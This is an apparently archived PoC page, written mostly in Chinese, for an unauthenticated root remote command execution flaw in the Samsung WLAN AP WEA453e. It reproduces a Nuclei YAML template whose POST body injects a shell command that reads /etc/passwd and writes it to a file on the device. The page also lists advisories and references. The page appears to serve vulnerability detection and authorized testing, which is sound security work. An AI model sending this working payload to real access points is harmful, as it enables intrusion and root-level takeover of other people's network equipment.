---
title: 'samsung-wlan-ap-rce: Samsung WLAN AP WEA453e - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Samsung WLAN AP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/samsung/samsung-wlan-ap-rce.yaml
biupoc_url: https://poc.biu.life/ti/Ve_lnjRMZies0-Og5-UZNL_Hq_KVFyMz2HX_1hvlZPzkdTqWwnxM8JBcwVUiaryslw8GIgpTIZxhCpiAJaaDmsoHi3vfBkPkgw-n4ikjdURtGDiBsociUA
references:
- https://nvd.nist.gov/vuln/detail/CVE-2025-34068
- https://omriinbar.medium.com/samsung-wlan-ap-wea453e-vulnerabilities-7aa4a57d4dba
- https://www.vulncheck.com/advisories/samsung-wlan-ap-wea453e-unauthenticated-rce
- https://s4e.io/tools/samsung-wlan-ap-remote-code-execution
- https://github.com/advisories/GHSA-93wv-9xc2-q2rq
- https://beaglesecurity.com/blog/vulnerability/samsung-wlan-ap-wea453e-rce.html
- https://gbhackers.com/samsung-wlan-ap-flaws/
- https://securityonline.info/critical-pre-auth-root-rce-found-in-samsung-wlan-aps-poc-published-patch-now/
- https://www.samsung.com/us/business/support/owners/product/400-series-wea453/
---

# samsung-wlan-ap-rce: Samsung WLAN AP WEA453e - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ve_lnjRMZies0-Og5-UZNL_Hq_KVFyMz2HX_1hvlZPzkdTqWwnxM8JBcwVUiaryslw8GIgpTIZxhCpiAJaaDmsoHi3vfBkPkgw-n4ikjdURtGDiBsociUA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Samsung WLAN AP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Samsung WLAN AP WEA453e is vulnerable to a pre-auth root remote command execution vulnerability, which means an attacker could run code as root remotely without logging in.

## PoC

```yaml
id: samsung-wlan-ap-rce

info:
  name: Samsung WLAN AP WEA453e - Remote Code Execution
  author: pikpikcu
  severity: critical
  description: Samsung WLAN AP WEA453e is vulnerable to a pre-auth root remote command execution vulnerability, which means an attacker could run code as root remotely without logging in.
  reference:
    - https://omriinbar.medium.com/samsung-wlan-ap-wea453e-vulnerabilities-7aa4a57d4dba
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-78
  metadata:
    max-request: 1
  tags: xss,samsung,rce,vuln

http:
  - method: POST
    path:
      - "{{BaseURL}}/(download)/tmp/poc.txt"

    body: "command1=shell%3Acat /etc/passwd|dd of=/tmp/poc.txt"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"
          - "bin:.*:1:1"
        part: body

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100fe4ef1996f291488d46ff7fbc4d7962b52f0ae84f1cd756185a2d413f3ef067102201f1c6e17d0ababe8d3494534c0edbad6c77fbf87c743afdac6c6c642b444cacd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_samsung-wlan-ap-rce-samsung-wlan-ap-wea453e-remote-code-execution.yaml`](../../pocs/2025/2025_samsung-wlan-ap-rce-samsung-wlan-ap-wea453e-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/samsung/samsung-wlan-ap-rce.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2025-34068
- https://omriinbar.medium.com/samsung-wlan-ap-wea453e-vulnerabilities-7aa4a57d4dba
- https://www.vulncheck.com/advisories/samsung-wlan-ap-wea453e-unauthenticated-rce
- https://s4e.io/tools/samsung-wlan-ap-remote-code-execution
- https://github.com/advisories/GHSA-93wv-9xc2-q2rq
- https://beaglesecurity.com/blog/vulnerability/samsung-wlan-ap-wea453e-rce.html
- https://gbhackers.com/samsung-wlan-ap-flaws/
- https://securityonline.info/critical-pre-auth-root-rce-found-in-samsung-wlan-aps-poc-published-patch-now/
- https://www.samsung.com/us/business/support/owners/product/400-series-wea453/
